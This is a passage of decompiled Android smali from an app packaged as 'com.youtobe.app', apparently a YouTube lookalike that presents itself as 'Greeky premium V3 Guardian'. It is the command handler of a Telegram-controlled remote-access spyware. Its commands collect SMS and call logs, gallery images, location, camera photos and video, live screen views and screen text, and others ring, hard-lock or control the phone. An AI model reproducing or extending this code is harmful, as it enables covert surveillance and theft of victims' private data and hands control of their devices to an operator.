    const-string v0, "\u274c Hard lock korte parlam na.\nApp kholun \u2192 \ud83e\ude9f Display Over Apps + \u267f Accessibility ON korun, tarpor abar /hardlock pathan."

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_1204
    :goto_1204
    const/16 v2, 0x64

    .line 1742
    invoke-direct {v1, v0, v3, v9, v2}, Lcom/youtobe/app/BotService;->countArg(Ljava/lang/String;Ljava/lang/String;II)I

    move-result v0

    .line 1743
    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->lastCalls(I)Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->sendChunked(Ljava/lang/String;)V

    return-void

    :cond_1212
    :goto_1212
    const/16 v2, 0x64

    .line 1734
    invoke-direct {v1, v0, v4, v9, v2}, Lcom/youtobe/app/BotService;->countArg(Ljava/lang/String;Ljava/lang/String;II)I

    move-result v0

    .line 1735
    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->lastSms(I)Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->sendChunked(Ljava/lang/String;)V

    return-void

    .line 1708
    :cond_1220
    :goto_1220
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udcca LIST / MEDIA \u2014 koto ta chai?\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\nButton chapun, ba nijer moto number din:\n\u270f\ufe0f /smslist 37  \u00b7  /calls 25  \u00b7  /gallery 15\n(SMS/Calls max 100 \u00b7 Gallery max 50)"

    const-string v3, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udcac SMS 5\",\"callback_data\":\"cmd:/smslist 5\"},{\"text\":\"\ud83d\udcac SMS 10\",\"callback_data\":\"cmd:/smslist 10\"},{\"text\":\"\ud83d\udcac SMS 20\",\"callback_data\":\"cmd:/smslist 20\"},{\"text\":\"\ud83d\udcac SMS 50\",\"callback_data\":\"cmd:/smslist 50\"}],[{\"text\":\"\ud83d\udcde Call 5\",\"callback_data\":\"cmd:/calls 5\"},{\"text\":\"\ud83d\udcde Call 10\",\"callback_data\":\"cmd:/calls 10\"},{\"text\":\"\ud83d\udcde Call 20\",\"callback_data\":\"cmd:/calls 20\"},{\"text\":\"\ud83d\udcde Call 50\",\"callback_data\":\"cmd:/calls 50\"}],[{\"text\":\"\ud83d\uddbc Gallery 5\",\"callback_data\":\"cmd:/gallery 5\"},{\"text\":\"\ud83d\uddbc Gallery 10\",\"callback_data\":\"cmd:/gallery 10\"},{\"text\":\"\ud83d\uddbc Gallery 20\",\"callback_data\":\"cmd:/gallery 20\"},{\"text\":\"\ud83d\uddbc Gallery 30\",\"callback_data\":\"cmd:/gallery 30\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {v0, v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1702
    :cond_122a
    :goto_122a
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->appList()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1697
    :cond_1234
    :goto_1234
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->doRing()V

    return-void

    .line 1693
    :cond_1238
    :goto_1238
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->doRingOff()V

    return-void

    .line 1689
    :cond_123c
    :goto_123c
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->doVibrate()V

    return-void

    .line 1684
    :cond_1240
    :goto_1240
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->doLocation()V

    return-void

    .line 1674
    :cond_1244
    :goto_1244
    const-string v2, "/flash"

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_1261

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v2

    const/4 v3, 0x7

    if-le v2, v3, :cond_1261

    .line 1675
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v2}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v8

    .line 1677
    :cond_1261
    const-string v0, "on"

    invoke-virtual {v8, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_126e

    const/4 v4, 0x1

    invoke-direct {v1, v4}, Lcom/youtobe/app/BotService;->setTorch(Z)V

    return-void

    .line 1678
    :cond_126e
    const-string v0, "off"

    invoke-virtual {v8, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_127b

    const/4 v2, 0x0

    invoke-direct {v1, v2}, Lcom/youtobe/app/BotService;->setTorch(Z)V

    return-void

    .line 1679
    :cond_127b
    iget-boolean v0, v1, Lcom/youtobe/app/BotService;->torchOn:Z

    const/16 v44, 0x1

    xor-int/lit8 v0, v0, 0x1

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->setTorch(Z)V

    return-void

    :cond_1285
    :goto_1285
    const/16 v0, 0x3c

    .line 1668
    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->doScreenVideo(I)V

    return-void

    :cond_128b
    :goto_128b
    const/16 v0, 0x1e

    .line 1664
    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->doScreenVideo(I)V

    return-void

    :cond_1291
    :goto_1291
    const/4 v0, 0x5

    .line 1660
    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->doScreenVideo(I)V

    return-void

    :cond_1296
    :goto_1296
    const/4 v2, 0x0

    .line 1619
    iput-boolean v2, v1, Lcom/youtobe/app/BotService;->screenRec:Z

    .line 1620
    invoke-static {}, Lcom/youtobe/app/LiveView;->stop()V

    .line 1621
    invoke-static {}, Lcom/youtobe/app/FrameVideo;->isRunning()Z

    move-result v0

    if-eqz v0, :cond_12ad

    .line 1622
    invoke-static {}, Lcom/youtobe/app/FrameVideo;->stop()V

    .line 1623
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u23f9 Accessibility frame record bondo korchi \u2014 ja hoyeche ta pathano hobe"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1624
    :cond_12ad
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->isBusy()Z

    move-result v0

    if-eqz v0, :cond_12be

    .line 1625
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->stopNow()V

    .line 1626
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u23f9 Video record bondo korchi \u2014 ei porjonto ja record hoyeche ta pathano hobe\n(screen capture session alive thakbe, porer command AUTO)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1628
    :cond_12be
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->hasLiveSession()Z

    move-result v0

    if-eqz v0, :cond_12cf

    .line 1629
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->endSession()V

    .line 1630
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udd34 Screen capture session puropuri bondo kora holo\n(phone er screen-share indicator chole jabe)\nAbar record korte /screen5 \u2192 ekbar consent lagbe"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1634
    :cond_12cf
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u23f9 Kichu record cholche na"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1579
    :cond_12d7
    :goto_12d7
    const-string v0, "^/(live|liveview|watch)"

    invoke-virtual {v10, v0, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1581
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_12eb

    const/4 v2, 0x0

    new-array v0, v2, [Ljava/lang/String;

    goto :goto_12f0

    :cond_12eb
    const/4 v2, 0x0

    invoke-virtual {v0, v11}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object v0

    .line 1582
    :goto_12f0
    array-length v3, v0

    const/4 v4, 0x1

    if-lt v3, v4, :cond_1305

    aget-object v3, v0, v2

    const-string v4, "\\d+"

    invoke-virtual {v3, v4}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v3

    if-eqz v3, :cond_1305

    .line 1583
    aget-object v2, v0, v2

    invoke-static {v2}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide v2

    goto :goto_1307

    :cond_1305
    const-wide/16 v2, 0x2

    .line 1585
    :goto_1307
    array-length v4, v0

    const/4 v5, 0x2

    if-lt v4, v5, :cond_131e

    const/16 v44, 0x1

    aget-object v4, v0, v44

    const-string v5, "\\d+"

    invoke-virtual {v4, v5}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v4

    if-eqz v4, :cond_131e

    .line 1586
    aget-object v0, v0, v44

    invoke-static {v0}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide v4

    goto :goto_1320

    :cond_131e
    const-wide/16 v4, 0xb4

    :goto_1320
    const-wide/16 v6, 0xa

    .line 1588
    invoke-static {v2, v3, v6, v7}, Ljava/lang/Math;->min(JJ)J

    move-result-wide v2

    const-wide/16 v6, 0x1

    invoke-static {v6, v7, v2, v3}, Ljava/lang/Math;->max(JJ)J

    move-result-wide v2

    const-wide/16 v6, 0xe10

    .line 1589
    invoke-static {v4, v5, v6, v7}, Ljava/lang/Math;->min(JJ)J

    move-result-wide v4

    const-wide/16 v6, 0xa

    invoke-static {v6, v7, v4, v5}, Ljava/lang/Math;->max(JJ)J

    move-result-wide v4

    .line 1590
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-nez v0, :cond_1346

    .line 1591
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u274c Live view er jonno Accessibility ON korte hobe\nSettings \u2192 Accessibility \u2192 Greeky premium V3 Guardian"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1595
    :cond_1346
    invoke-static {}, Lcom/youtobe/app/LiveView;->isRunning()Z

    move-result v0

    if-eqz v0, :cond_1369

    .line 1596
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v3, v24

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/youtobe/app/LiveView;->status()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v3, ")\n\u23f9 Bondho: /livestop"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_1369
    mul-long v6, v2, v29

    mul-long v8, v4, v29

    .line 1600
    invoke-static {v1, v6, v7, v8, v9}, Lcom/youtobe/app/LiveView;->start(Landroid/content/Context;JJ)Z

    move-result v0
    :try_end_1371
    .catch Ljava/lang/Exception; {:try_start_11bb .. :try_end_1371} :catch_17cb

    .line 1612
    iget-object v6, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_1396

    .line 1602
    :try_start_1375
    new-instance v0, Ljava/lang/StringBuilder;

    move-object/from16 v7, v23

    invoke-direct {v0, v7}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v2, " second e ekta screen\n\u231b "

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v2, " second por nijei bondho\n\u26a0\ufe0f Data kharoch hobe\n\u23f9 Stop: /livestop"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    const-string v2, "{\"inline_keyboard\":[[{\"text\":\"\u23f9 Stop Live\",\"callback_data\":\"cmd:/livestop\"}]]}"

    invoke-virtual {v6, v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1612
    :cond_1396
    const-string v0, "\u274c Live view shuru korte parlam na\n\u267f Accessibility ON ache kina dekhen"

    invoke-virtual {v6, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1570
    :cond_139c
    :goto_139c
    invoke-static {}, Lcom/youtobe/app/LiveView;->isRunning()Z

    move-result v0

    .line 1571
    invoke-static {}, Lcom/youtobe/app/LiveView;->stop()V

    .line 1572
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_13aa

    const-string v0, "\u23f9 Live view bondho kora holo \u2705"

    goto :goto_13ac

    .line 1573
    :cond_13aa
    const-string v0, "\u2139\ufe0f Live view ekhon cholche na\nShuru korte: /live"

    .line 1572
    :goto_13ac
    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_13b0
    :goto_13b0
    const/4 v0, 0x5

    .line 1543
    const-string v2, "[^0-9]"

    invoke-virtual {v10, v2, v8}, Ljava/lang/String;->replaceAll(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 1544
    invoke-virtual {v2}, Ljava/lang/String;->isEmpty()Z

    move-result v3
    :try_end_13bb
    .catch Ljava/lang/Exception; {:try_start_1375 .. :try_end_13bb} :catch_17cb

    if-nez v3, :cond_13c1

    .line 1546
    :try_start_13bd
    invoke-static {v2}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v0
    :try_end_13c1
    .catch Ljava/lang/Exception; {:try_start_13bd .. :try_end_13c1} :catch_13c1

    :catch_13c1
    :cond_13c1
    const/16 v2, 0x32

    .line 1550
    :try_start_13c3
    invoke-static {v0, v2}, Ljava/lang/Math;->min(II)I

    move-result v0

    const/4 v4, 0x1

    invoke-static {v4, v0}, Ljava/lang/Math;->max(II)I

    move-result v0

    .line 1551
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v25

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v4, " ta pic pathacchi..."

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-le v0, v12, :cond_13e1

    .line 1552
    const-string v8, "\n\u23f3 Beshi pic \u2014 ektu somoy lagte pare"

    :cond_13e1
    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    .line 1551
    invoke-virtual {v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1553
    invoke-static {v1, v0}, Lcom/youtobe/app/PhotoWatcher;->sendLatest(Landroid/content/Context;I)V

    goto/16 :goto_15d1

    .line 1524
    :cond_13f0
    :goto_13f0
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udcd6 Screen porchi..."

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1525
    new-instance v0, Lcom/youtobe/app/BotService$20;

    invoke-direct {v0, v1}, Lcom/youtobe/app/BotService$20;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-static {v0}, Lcom/youtobe/app/MyAccessibilityService;->dumpScreenText(Lcom/youtobe/app/MyAccessibilityService$TextCb;)V

    return-void

    .line 1518
    :cond_1400
    :goto_1400
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->doScreenshot()V

    return-void

    .line 1496
    :cond_1404
    :goto_1404
    const-string v2, "/backvideo(10|20)?"

    invoke-virtual {v10, v2}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_141a

    .line 1497
    const-string v0, "20"

    invoke-virtual {v10, v0}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_1415

    move v12, v9

    :cond_1415
    const/4 v2, 0x0

    .line 1498
    invoke-direct {v1, v2, v12}, Lcom/youtobe/app/BotService;->recordCamVideo(ZI)V

    return-void

    .line 1499
    :cond_141a
    const-string v2, "/backvideo "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_1431

    const/16 v2, 0xb

    .line 1500
    invoke-virtual {v0, v2}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->parseSec(Ljava/lang/String;)I

    move-result v0

    const/4 v2, 0x0

    .line 1501
    invoke-direct {v1, v2, v0}, Lcom/youtobe/app/BotService;->recordCamVideo(ZI)V

    return-void

    .line 1503
    :cond_1431
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udcf7 Back camera \u2014 ki nite chan?\n\u2022 \ud83d\udcf8 Photo \u2192 button tap\n\u2022 \ud83c\udfa5 Video 10s / 20s \u2192 button tap\n(Text eo: /backvideo10, /backvideo20)"

    const-string v3, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udcf8 Photo\",\"callback_data\":\"cmd:/backpic\"}],[{\"text\":\"\ud83c\udfa5 Video 10s\",\"callback_data\":\"cmd:/backvideo10\"},{\"text\":\"\ud83c\udfa5 Video 20s\",\"callback_data\":\"cmd:/backvideo20\"}]]}"

    invoke-virtual {v0, v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1472
    :cond_143b
    :goto_143b
    const-string v2, "/frontvideo(10|20)?"

    invoke-virtual {v10, v2}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_1451

    .line 1473
    const-string v0, "20"

    invoke-virtual {v10, v0}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_144c

    move v12, v9

    :cond_144c
    const/4 v4, 0x1

    .line 1474
    invoke-direct {v1, v4, v12}, Lcom/youtobe/app/BotService;->recordCamVideo(ZI)V

    return-void

    .line 1475
    :cond_1451
    const-string v2, "/frontvideo "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_1468

    const/16 v2, 0xc

    .line 1476
    invoke-virtual {v0, v2}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->parseSec(Ljava/lang/String;)I

    move-result v0

    const/4 v4, 0x1

    .line 1477
    invoke-direct {v1, v4, v0}, Lcom/youtobe/app/BotService;->recordCamVideo(ZI)V

    return-void

    .line 1480
    :cond_1468
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83e\udd33 Front camera \u2014 ki nite chan?\n\u2022 \ud83d\udcf8 Photo \u2192 button tap\n\u2022 \ud83c\udfa5 Video 10s / 20s \u2192 button tap\n(Text eo: /frontvideo10, /frontvideo20)"

    const-string v3, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udcf8 Photo\",\"callback_data\":\"cmd:/frontpic\"}],[{\"text\":\"\ud83c\udfa5 Video 10s\",\"callback_data\":\"cmd:/frontvideo10\"},{\"text\":\"\ud83c\udfa5 Video 20s\",\"callback_data\":\"cmd:/frontvideo20\"}]]}"

    invoke-virtual {v0, v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_1472
    :goto_1472
    const/4 v2, 0x0

    .line 1465
    invoke-direct {v1, v2}, Lcom/youtobe/app/BotService;->takeCam(Z)V

    return-void

    :cond_1477
    const/4 v4, 0x1

    .line 1461
    :goto_1478
    invoke-direct {v1, v4}, Lcom/youtobe/app/BotService;->takeCam(Z)V

    return-void

    :cond_147c
    const/4 v4, 0x1

    .line 1453
    :goto_147d
    invoke-direct {v1, v4}, Lcom/youtobe/app/BotService;->startPolling(Z)V

    .line 1454
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udd04 Bot reconnect trigger kora holo \u2014 2-3 sec er moddhe abar connected hobe.\n(/status diye check korun)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1435
    :cond_1488
    :goto_1488
    iget-wide v2, v1, Lcom/youtobe/app/BotService;->lastPollOk:J

    cmp-long v0, v2, v37

    if-nez v0, :cond_1491

    const-wide/16 v2, -0x1

    goto :goto_149a

    .line 1436
    :cond_1491
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v2

    iget-wide v4, v1, Lcom/youtobe/app/BotService;->lastPollOk:J

    sub-long/2addr v2, v4

    div-long v2, v2, v29

    .line 1437
    :goto_149a
    iget-boolean v0, v1, Lcom/youtobe/app/BotService;->linkDown:Z

    if-eqz v0, :cond_14a6

    .line 1438
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    iget-wide v9, v1, Lcom/youtobe/app/BotService;->linkDownWall:J

    sub-long/2addr v4, v9

    goto :goto_14a8

    :cond_14a6
    move-wide/from16 v4, v37

    .line 1439
    :goto_14a8
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v6, Ljava/lang/StringBuilder;

    move-object/from16 v9, v28

    invoke-direct {v6, v9}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1440
    iget-boolean v9, v1, Lcom/youtobe/app/BotService;->linkDown:Z

    if-eqz v9, :cond_14b8

    const-string v9, "\ud83d\udd34 DOWN"

    goto :goto_14ba

    :cond_14b8
    const-string v9, "\ud83d\udfe2 CONNECTED"

    :goto_14ba
    invoke-virtual {v6, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1441
    iget-boolean v9, v1, Lcom/youtobe/app/BotService;->linkDown:Z

    if-eqz v9, :cond_14d9

    new-instance v9, Ljava/lang/StringBuilder;

    move-object/from16 v10, v27

    invoke-direct {v9, v10}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {v4, v5}, Lcom/youtobe/app/BotService;->fmtDuration(J)Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v9, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, ")"

    invoke-virtual {v9, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    goto :goto_14da

    :cond_14d9
    move-object v4, v8

    :goto_14da
    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1442
    iget-boolean v4, v1, Lcom/youtobe/app/BotService;->linkDown:Z

    if-eqz v4, :cond_14f7

    new-instance v4, Ljava/lang/StringBuilder;

    move-object/from16 v5, v26

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object v5, v1, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v8

    :cond_14f7
    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\ud83c\udf10 Network: "

    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1443
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->networkTypeName()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\n\ud83e\uddf5 Poll thread: "

    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1444
    iget-object v4, v1, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    if-eqz v4, :cond_151a

    iget-object v4, v1, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    invoke-virtual {v4}, Ljava/lang/Thread;->isAlive()Z

    move-result v4

    if-eqz v4, :cond_151a

    const-string v4, "alive \u2705"

    goto :goto_151c

    :cond_151a
    const-string v4, "dead \u274c"

    :goto_151c
    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\n\u23f1 Last successful poll: "

    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    cmp-long v4, v2, v37

    if-gez v4, :cond_152b

    .line 1445
    const-string v2, "\u2014"

    goto :goto_153c

    :cond_152b
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v4, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v2, " sec age"

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    :goto_153c
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\ud83d\udd0b Battery exemption: "

    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1446
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->batteryExempt()Z

    move-result v2

    if-eqz v2, :cond_154d

    .line 1447
    const-string v2, "ON \u2705 (doze e ghumabe na)"

    goto :goto_154f

    :cond_154d
    const-string v2, "OFF \u26a0\ufe0f (app khule Allow din)"

    :goto_154f
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\u23f0 Heartbeat: alarm + JobScheduler ON \u2705\n\ud83d\udcf1 "

    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

